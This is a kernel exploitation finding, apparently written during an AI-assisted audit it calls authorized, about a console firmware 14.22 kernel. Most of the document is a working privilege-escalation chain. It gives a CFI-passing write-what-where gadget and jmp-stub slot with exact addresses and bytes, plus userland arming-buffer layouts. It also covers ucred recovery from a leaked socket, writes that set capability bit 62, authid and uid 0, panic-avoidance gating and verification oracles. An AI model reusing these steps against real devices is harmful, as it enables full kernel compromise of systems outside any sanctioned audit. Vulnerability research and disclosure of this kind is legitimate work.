# finding-f7-firewrite — F7 WRITE_STUB fire validation + cap-62 RMW arming + ucred recovery + oracle

2026-12-16. Authorized Sony HackerOne kernel audit. Static read-only on `14.22/kernel.elf`
(base `0xffffffff80210000`, exec segment `[0x80210000,0x80ef0000)`, offset `0x10000`). rizin 0.9.1 +
capstone 5.0.7, direct byte reads. `running = static + SLIDE`. No console, no probe edits.
Scope: validate the F7 self-verify-before-fire WRITE path end-to-end and pin the exact cap-62 arming.

---

## VERDICT

- **The F7 write primitive is REAL and CFI-clean — confirmed byte-for-byte.** The write gadget
  `sub_806377a0` is reached through a unique, CFI-valid jmp-stub slot `0x804699e0`. (HIGH confidence.)
- **CRITICAL CORRECTION to the goal/working-notes:** the value planted at `O+0x38` (kl_lock) and the
  sentinel the self-verify loop must compare against is the **SLOT `0x804699e0` (RVA `0x2599e0`)**, NOT the
  gadget `0x806377a0` (RVA `0x4277a0`). Planting the gadget address directly **PANICS** (it is above the
  CFI class base → range-check fails). `0x4277a0` is the gadget RVA for *disassembly*; `0x2599e0` is the
  *stored/fired/self-verified* value.
- **cap-62 is a JS-side RMW over a pure write-what-where** (the gadget cannot OR). F12-read old caps,
  `|=1<<62` in JS, store the full qword. Exact arming buffer below.
- **ucred is recovered with ZERO fires** via the leaked PF_ROUTE `socket*`: `ucred = F12_read64(so+0x318)`.
  TD/curthread is **not needed** (and is not leakable) for cap-62.
- **The fire is panic-free when self-verified:** on a reclaim MISS we simply do not issue the `EV_ADD`, so
  no kernel call occurs. `O+0x40` (kl_unlock) must additionally be armed with a benign slot for *teardown*
  safety (`0x80469320`, a no-op void(void*) that ignores its arg).
- **Oracle: `sc587` get_authinfo** (`buf[1] = *(ucred+0x60) & 0x7000…`), plus the stronger imperative
  `F12_read64(ucred+0x60)` direct read-back. **`sc636` is not a corroborated oracle in this corpus** — see §5.

---

## 1. WRITE gadget + CFI-validity (the WRITE_STUB)

### 1a. Gadget body — `0x806377a0` (RVA `0x4277a0`), verified byte-exact
Bytes `55 4889e5 488b4f18 488b07 488b89880000 00 48894810 5d c3` (matches finding-15's claim):
```
0xffffffff806377a0  55              push rbp
0xffffffff806377a1  4889e5          mov  rbp, rsp
0xffffffff806377a4  488b4f18        mov  rcx, [rdi+0x18]     ; A   = *(rdi+0x18)
0xffffffff806377a8  488b07          mov  rax, [rdi]          ; rax = *(rdi)          (DEST base)
0xffffffff806377ab  488b89880000..  mov  rcx, [rcx+0x88]     ; VAL = *(A+0x88)
0xffffffff806377b2  48894810        mov  [rax+0x10], rcx     ; *** WRITE VAL -> *(rdi)+0x10 ***
0xffffffff806377b6  5d              pop  rbp
0xffffffff806377b7  c3              ret
```
So with `rdi = kl_lockarg = *(O+0x58)`:

> **DEST = `*(rdi) + 0x10`  ;  VALUE = `*( *(rdi+0x18) + 0x88 )`**

Both `*(rdi)` and `*(rdi+0x18)` are values WE place in the userland arming buffer (SMAP OFF in the
galberik ROP context ⇒ kernel reads/writes the userland buffer directly). No kernel-VA linchpin: the only
kernel pointer dereferenced is `rax=*(rdi)`, and it is only used as a *store base* (`[rax+0x10]`), never
re-read. The two reads on the VALUE side (`*(rdi+0x18)`, `*(…+0x88)`) are both satisfied by the userland
buffer.

### 1b. CFI validity — the gadget is reached via a SLOT, not directly (the essential fact)
Fire site in `kqueue_register` (re-`EV_ADD` of the stale knote), verified:
```
8051b31f  mov r15,[r13+0x10]   ; r15 = kn->kn_knlist = O+0x30   (reclaimed softc's knlist sub-struct)
8051b323  test r15,r15 ; jz    ; (NULL-guard: if kn_knlist==0 the whole call is skipped)
8051b328  mov rbx,[r15+0x08]   ; rbx = kl_lock    = *(O+0x38)   [CONTROLLED]
8051b32c  lea rax,[0x8046d260] ; CFI class base (HIGH bound)
8051b333  sub rax,rbx
8051b336  ror rax,3
8051b33a  cmp rax,0x8ca        ; (base-rbx) must be 8*k, k<=0x8ca (=2250)
8051b340  jnbe 0x8051b5d0      ; CFI FAIL -> vpanic/ud2
8051b346  mov rdi,[r15+0x28]   ; rdi = kl_lockarg = *(O+0x58)   [CONTROLLED]
8051b34a  call rbx             ; *** fires target(kl_lockarg) ***
```
The stored pointer the kernel CFI-checks is `rbx = *(O+0x38)`. The `void(void*)` class is the 2251-entry
jmp-stub table `[0x80468c10 .. 0x8046d260]` (stride 8). **Scanned the entire exec segment:** the ONLY
pointer in the class that tail-jmps to the write gadget is the unique slot:
```
0xffffffff804699e0  e9 bbdd1c00   jmp 0xffffffff806377a0   ; + cc cc (int3 pad)   -- WRITE_STUB
```
CFI arithmetic for the slot (verified): `base - slot = 0x8046d260 - 0x804699e0 = 0x3880`; low 3 bits = 0;
`0x3880 >> 3 = 0x710 ≤ 0x8ca` ⇒ **PASS**. The gadget `0x806377a0` itself is `> 0x8046d260` ⇒
`base-gadget` is negative ⇒ `ror` → huge ⇒ `jnbe` ⇒ **PANIC**. Hence:

> **`WRITE_SLOT = 0x804699e0` (RVA `0x2599e0`). Plant `O+0x38 = WRITE_SLOT + SLIDE`.
> Self-verify compares `*(O+0x38)` to `WRITE_SLOT + SLIDE`, NOT to the gadget.**

### 1c. Generic write-what-where arming (userland buffer `B`, `rdi=&B`)
To write arbitrary 64-bit `V` to arbitrary kernel `DEST`:
```
B+0x00 : (qword) = DEST - 0x10          ; so *(rdi)+0x10 == DEST
B+0x18 : (qword) = &B  (B's userland VA); so *(rdi+0x18)==B, VALUE read = *(B+0x88)
B+0x88 : (qword) = V                    ; VALUE
and set  *(O+0x58) = &B                 ; kl_lockarg = &B
```
Self-referential `B+0x18=&B` keeps everything in one buffer. (A two-buffer variant — `B+0x18 = &Bv-0x88`
with `*Bv = V` — is equivalent; the self-referential form is simpler and has no overlap: `0x00,0x18,0x88`
are distinct.)

---

## 2. cap-62 RMW — exact arming

The gadget stores a **full qword** and has **no OR**. cap-62 must therefore be a JS-side read-modify-write;
the now-working imperative F12 read makes this a clean measure-then-commit (preserves the existing cap bits,
notably cap-61 which the on-console sc587 showed set: `buf[1]=0x2000…`).

Sequence (all reads via proven F12 arbitrary kernel READ):
```
1. ucred = F12_read64(leaked_so + 0x318)          ; so_cred  (see §3)
2. old   = F12_read64(ucred + 0x60)               ; current cap[0] bitmask
3. new   = old | 0x4000000000000000               ; set bit 62 in JS (RMW, preserves other bits)
4. arm B (userland), reclaim O:
     B[0x00] = ucred + 0x50        ; DEST = (ucred+0x50)+0x10 = ucred+0x60     ✓
     B[0x18] = &B                  ; VALUE source = *(B+0x88)
     B[0x88] = new                 ; the RMW'd cap qword
     O+0x38  = WRITE_SLOT  + SLIDE ; = 0x804699e0 + SLIDE   (kl_lock -> write gadget)
     O+0x40  = BENIGN_SLOT + SLIDE ; = 0x80469320 + SLIDE   (kl_unlock, teardown no-op; see §4)
     O+0x58  = &B                  ; kl_lockarg = &B
5. SELF-VERIFY: if F12_read64(*(kn+0x10) + 0x08) == WRITE_SLOT+SLIDE  -> issue EV_ADD (FIRE)
                else re-arm/retry (NO fire)
6. FIRE writes new -> ucred+0x60.
7. oracle (see §5).
```
Double-indirection with SMAP-off userland pointers is sound: `rdi=&B`(user) → `*(rdi)=ucred+0x50`(kernel
scalar we placed) used only as `[+0x10]` store base; `*(rdi+0x18)=&B`(user) → `*(&B+0x88)=new`(user).
The single kernel *write* lands at `ucred+0x60`; every kernel *read* the gadget needs is on the userland
buffer. No extra linchpin. Confirmed matches the goal's stated scheme (`*(rdi)=ucred+0x50`, value via a
controlled buffer at `+0x88`).

**One F7 fire = one qword write ⇒ cap-62 = 1 fire.** Each fire is a fresh dangle→reclaim→self-verify→fire
cycle (reclaim is retryable). For full root, repeat the identical template with a different DEST/VALUE —
authid (§3) and `cr_uid/cr_ruid` — as separate fires.

---

## 3. ucred / TD recovery

### 3a. Recommended: leaked `socket*` → ucred (NO fire, one F12 read)
Per `finding-f12-ucred-bridge.md` (verified there): the F12 `RTM_GET`/`rt_msg2` over-read leaks our own
PF_ROUTE **`struct socket *so`** (saved r13==r14 at `author+0x98/0xa0`). `so_cred` sits at **`socket+0x318`**
(`sonewconn` `0x80710770` stores `crhold(parent->so_cred @ +0x318)`; `socreate` sets `so_cred=crhold(td_ucred)`).
Therefore:
```
ucred_VA = F12_read64(leaked_so + 0x318)
```
With imperative F12 this is a single read — it **supersedes** the old 2-fire bridge (which burned fire-1
just to leak ucred). TD/curthread is **not required** for cap-62.

### 3b. TD/curthread (not needed; documented): `td_ucred = td + 0x140`
Offset `td+0x140` is confirmed (cap62-body §1b: `mov rdi,[rax+0x140]` as a `ucred*` ×241; direct witness
at `0x80d554a9` with `rax=gs:[0]=curthread`). But curthread is in `gs:[0]` (pcpu), not reachable from JS,
and the F12 route-frame does **not** leak `td_ucred` or curthread (that frame only parks `so` in a
callee-saved reg). So there is **no imperative curthread leak**; the `so+0x318` bridge removes the need.
(The old pass-based `ClobberRestoreImpl` recovered TD from a saved-r13 sleepq stack slot — that was a
frame-pivot artifact, not available/needed here.)

### 3c. authid — should F7 also set it? Cross-check vs `finding-cap62-body-validate.md`
- **cap-62 itself does NOT need authid.** The master gate `ctx_flag_test_bit62 @0x80811680` reads *only*
  `ucred+0x60` bit 62. One cap-62 fire opens it.
- **For authid-gated downstream ops, set authid = `0x480100000000002c`** (confirmed correct, do NOT use
  ZZB's `0x4800000000000010`): it is the only value that passes BOTH the gc entry gate `0x80811e10`
  (`{0x4800000000000009, 0x480100000000002c}`) AND the authid *class range* check `0x808116e0`
  (`(0x480100000000002c & 0xff0f…)+0xb7ff… >>49 == 0`). On-console our sandbox authid read back as 0
  (sc587 whitelist miss), so an authid-gated syscall needs this write. authid is a plain qword overwrite
  (not RMW): `DEST=ucred+0x58` ⇒ `B[0]=ucred+0x48`, `B[0x88]=0x480100000000002c`. One extra fire.
- Root (optional): qword `0 → ucred+0x04` (sets `cr_uid=cr_ruid=0`). `DEST=ucred+0x04` ⇒ `B[0]=ucred-0x0c`,
  `B[0x88]=0`. Unaligned 8-byte store is fine on x86; cap62-body already validated this write as safe.
- **Do NOT write `cr_prison` (`ucred+0x30`)** with a scalar — it is a pointer a jail check derefs → fault.
  Jailed-root-with-cap-62 is a stable non-panicking state. (cap62-body §3.)

**Recommendation for the F7 deliverable:** fire-1 = cap-62 (opens master gate, verify via oracle); then,
only if a downstream authid-gated privileged syscall is invoked, fire-2 = authid, fire-3 = root — same
arming template, retryable.

---

## 4. Non-fatal MISS + teardown safety (panic-free guarantee)

- **MISS during the loop is trivially safe:** the self-verify (`*(O+0x38)==WRITE_SLOT+SLIDE`) *gates the
  `EV_ADD`*. If reclaim did not land our content, we **do not register** → **no kernel call** → no CFI
  check, no crash. This is the whole 0%-panic design; it does not rely on the foreign content being benign.
- **Secondary (even if one did fire on foreign content):** the object's *original* post-`knlist_init`
  content has `kl_lock` = the legit `knlist_mtx_lock` slot `0x80469310` (CFI-valid) → a legit lock → no
  crash; only *random* heap content fails CFI. But we never fire on a miss, so this is only a backstop.
- **EV_ADD fires exactly ONE controlled call through O.** Verified: `kqueue_register` has exactly two
  `void(void*)`-class CFI sites (`cmp …,0x8ca`, base `0x8046d260`): the fire at `0x8051b32c` (via
  `r15=O+0x30`) and one at `0x8051b3a1` that dereferences `[r13+0x68]` (the kq's own knlist, **not** O).
  No `kl_unlock` through `O+0x40` is reached in the `EV_ADD` path. So the cap-62 write fires once; no
  paired double-write.
- **Teardown requires a benign `O+0x40`.** When the kqueue/knote is later torn down (`EV_DELETE`/close),
  `knlist_remove` `0x8051c860` does `call kl_unlock(*(O+0x58))` through `O+0x40` (gate2 §3). To keep
  teardown panic-free, arm:
  ```
  BENIGN_SLOT = 0x80469320 (RVA 0x259320)  ->  0x8051c9b0 : push rbp; mov rbp,rsp; pop rbp; ret
  ```
  A verified `void(void*)` no-op that **ignores rdi** (so `kl_unlock(&B)` is a harmless return). Set
  `O+0x40 = BENIGN_SLOT + SLIDE`. (Many such slots exist; this one neighbours the knlist mtx fns.)

---

## 5. cap-62 oracle

### 5a. Primary (imperative, strongest): direct F12 read-back
`F12_read64(ucred+0x60) & 0x4000000000000000 != 0`. We already hold F12 arbitrary read, so this is the
immediate, authoritative post-fire confirmation — no syscall round-trip, no whitelist caveats.

### 5b. `sc587` get_authinfo — the established legit oracle (confirmed in kernel)
Handler `sub_806eaab0` (get_authinfo, syscall 587) verified: zeros a `0x88` out-buffer, resolves the
target proc's `ucred` (`v19 = *(proc+0x40)` = p_ucred), reads `authid` at `ucred+0x58`, and copies out
cap bits from `ucred+0x60`. On-console (finding-s1-cap62-attack §"On-console facts"):
```
sc587(pid=0, &buf136) unprivileged  ->  buf[1] = *(ucred+0x60) & 0x7000000000000000   (cap bits 60-62)
```
So **`(buf[1] >> 62) & 1`** is cap-62. Call before/after the fire; `buf[1]` flips from `0x2000…` (cap-61
only, our sandbox baseline) to `0x6000…` after a correct cap-62 fire. (authid is NOT revealed
unprivileged — whitelist miss — so sc587 is a *caps* oracle, not an authid oracle.)

### 5c. Functional/positive oracle
Any cap-62-GATED syscall that returned `EPERM` pre-fire and succeeds post-fire (e.g. `mdbg_call` sc573,
`suspend/resume_process` 561/562 — the sweep lists the cap-62-gated set). Succeeds only once bit 62 is set.

### 5d. `sc636` — NOT corroborated
There is **no syscall-636 cap-62 oracle in this corpus.** The only "636" reference is a *source line*
(`mdbg-debug-rwmem.md`: "cap-62 (line 636)" inside `mdbg_call` cmd `0xA`), not syscall 636. Treat the
goal's "sc636" as a mis-reference to the `mdbg_call` cap-62 path; use §5a/§5b/§5c instead. (If a distinct
sc636 is intended, it must be re-identified from the 14.00 sysent — no evidence for it here.)

---

## 6. RVA stability / 14.00 caveat + a cheap pre-fire RVA self-check

All concrete addresses are **14.22 static** (`+SLIDE` to run). Per gate2 §5, the CFI *scheme*, jmp-stub
format, and the *existence* of the write gadget + benign slot are structure-stable, but class membership
(hence exact slot/gadget RVAs) differs across firmwares; `finding-f12-ucred-bridge.md` lists these exact
RVAs as "usable on 14.00 (shift≈0)" while flagging that the near-zero-shift is **unproven**. Per CLAUDE.md
everything is dumped from the console — so **confirm the RVAs on the live 14.00 kernel with F12 before
firing** (this folds naturally into the self-verify loop and needs no external dump):
```
assert F12_read(WRITE_SLOT+SLIDE, 5)  == e9 <rel32 to 0x806377a0+SLIDE>   ; slot is the jmp-stub
assert F12_read(0x806377a0+SLIDE, 24) == 55 4889e5 488b4f18 488b07 488b89880000 00 48894810 5d c3
assert F12_read(BENIGN_SLOT+SLIDE, 5) == e9 <rel32 to 0x8051c9b0+SLIDE>
```
If any byte mismatches, the 14.00 class membership shifted → re-derive the slot by scanning the on-console
CFI table `[0x80468c10..0x8046d260]+SLIDE` for the `e9`-jmp whose target body is the gadget bytes above.
This makes the whole fire RVA-self-healing on-console.

---

## Address summary (14.22 static; `+SLIDE` to run)
| name | VA | RVA | role |
|---|---|---|---|
| WRITE gadget `sub_806377a0` | `0x806377a0` | `0x4277a0` | disasm target; `*( *(rdi)+0x10 ) = *( *(rdi+0x18)+0x88 )` |
| **WRITE_SLOT** | `0x804699e0` | `0x2599e0` | **planted/self-verified `O+0x38` (kl_lock)** |
| BENIGN_SLOT (no-op) | `0x80469320` | `0x259320` | planted `O+0x40` (kl_unlock; teardown-safe) → `0x8051c9b0` |
| CFI class base (HIGH) | `0x8046d260` | `0x25d260` | range-check anchor (`(base-T)>>3 ≤ 0x8ca`) |
| fire site (`kqueue_register`) | `0x8051b34a` | `0x30b34a` | `call rbx` = `kl_lock(kl_lockarg)` |
| get_authinfo (sc587) | `0x806eaab0` | `0x4daab0` | caps oracle (`buf[1]=*(ucred+0x60)&0x7000…`) |
| so_cred offset | — | `+0x318` | `ucred = *(leaked_so+0x318)` |
| td_ucred offset | — | `+0x140` | (not needed; documented) |
| ucred cap[0] / authid | — | `+0x60 / +0x58` | cap-62 bit 62 / authid `0x480100000000002c` |

## Caveats
- Galberik ROP context = SMAP OFF (required for userland `kl_lockarg`/`B`); if SMAP is ever on, `B` must be
  a kernel VA and the no-linchpin property is lost.
- `leaked_so` and `ucred_VA` are runtime values (no SLIDE); only the slot/gadget/CFI RVAs take SLIDE.
- Per-thread `td_ucred` elevation is transient; cap-62 here targets the shared `ucred` directly, so the
  grant persists for the process (refreshed from `p_ucred` normally). For a persistent global, a separate
  securityFlags write is orthogonal to this cap-62 body.

## Next step
On-console: run the §6 F12 RVA self-check, then the §2 single cap-62 fire, and read the §5a/§5b oracle.
The one unverified-here assumption is 14.00≡14.22 class membership — the §6 self-check settles it live.
